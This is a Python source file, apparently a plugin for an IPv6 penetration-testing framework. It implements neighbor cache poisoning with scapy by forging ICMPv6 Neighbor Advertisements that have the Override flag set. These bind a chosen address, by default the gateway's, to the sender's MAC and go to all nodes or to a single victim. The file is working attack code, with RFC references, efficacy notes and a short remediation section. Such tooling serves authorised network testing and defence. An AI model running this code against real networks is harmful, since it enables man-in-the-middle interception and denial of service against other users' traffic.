"""Neighbor cache poisoning via spoofed Neighbor Advertisements (survey 2.2.2).

Root cause: ND is unauthenticated (RFC 3756). An attacker sends a Neighbor
Advertisement (ICMPv6 136) binding someone else's IPv6 address - typically the default
router's - to the attacker's MAC, with the Override flag set so the victim replaces its
cache entry (RFC 4861 Sec 7.2.5). The result is a man-in-the-middle or a black hole.

By default this targets every host via the all-nodes multicast (ff02::1), impersonating
the gateway. A single unicast victim can be poisoned with --victim (+ --victim-mac, or
it is resolved in attack mode).
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, IPv6

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption


class NASpoof(AttackPlugin):
    id = "nd-na-spoof"
    name = "Neighbor cache poisoning (NA spoofing)"
    category = "nd"
    aliases = ("na-spoof", "na")
    description = (
        "Forge Neighbor Advertisements (ICMPv6 136, Override set) binding a victim "
        "address (e.g. the gateway) to your MAC - the IPv6 equivalent of ARP spoofing."
    )
    survey_ref = "2.2.2"
    rfc_refs = ("RFC 3756 Sec 4.1.1", "RFC 4861 Sec 7.2.5", "RFC 9131 Sec 10")
    efficacy = (
        "Link-local only: bites hosts and routers that accept unsolicited Override NAs without "
        "SAVI or ND inspection; SEND or RA-Guard-class ND protections defeat it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("impersonate", "IPv6 address to claim (e.g. the gateway's address)",
                         default="fe80::1"),
            PluginOption("victim", "who to send the NA to (default all-nodes ff02::1)",
                         default=wire.ALL_NODES),
            PluginOption("victim-mac", "L2 destination MAC for a unicast victim", default=None),
            PluginOption("router", "set the Router (R) flag", default=False, is_flag=True),
            PluginOption("solicited", "set the Solicited (S) flag", default=False, is_flag=True),
            PluginOption("no-override", "clear the Override (O) flag", default=False,
                         is_flag=True),
            PluginOption("lladdr", "MAC address to bind to the impersonated IP (default: smac)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        impersonate = ctx.opt("impersonate", "fe80::1")
        victim = ctx.opt("victim", wire.ALL_NODES)
        override = 0 if ctx.opt("no-override") else 1
        router = 1 if ctx.opt("router") else 0
        solicited = 1 if ctx.opt("solicited") else 0
        lladdr = ctx.opt("lladdr") or ctx.src_mac

        dst_mac = wire.peer_mac(victim, ctx.interface, sending=ctx.mode.sends_packets,
                                explicit=ctx.opt("victim-mac"))
        eth = wire.ether_for(victim, ctx.src_mac, dst_mac=dst_mac)
        na = ICMPv6ND_NA(tgt=impersonate, R=router, S=solicited, O=override)
        pkt = (eth / IPv6(src=impersonate, dst=victim, hlim=255)
               / na / ICMPv6NDOptDstLLAddr(lladdr=lladdr))
        return [pkt]

    def remediation(self) -> str:
        return (
            "Enable SAVI / IPv6 Snooping and ND inspection on the switch so an IP-to-MAC "
            "binding cannot be claimed from an unauthorised port (RFC 7039); SEND "
            "(RFC 3971) authenticates ND but is rarely deployed."
        )
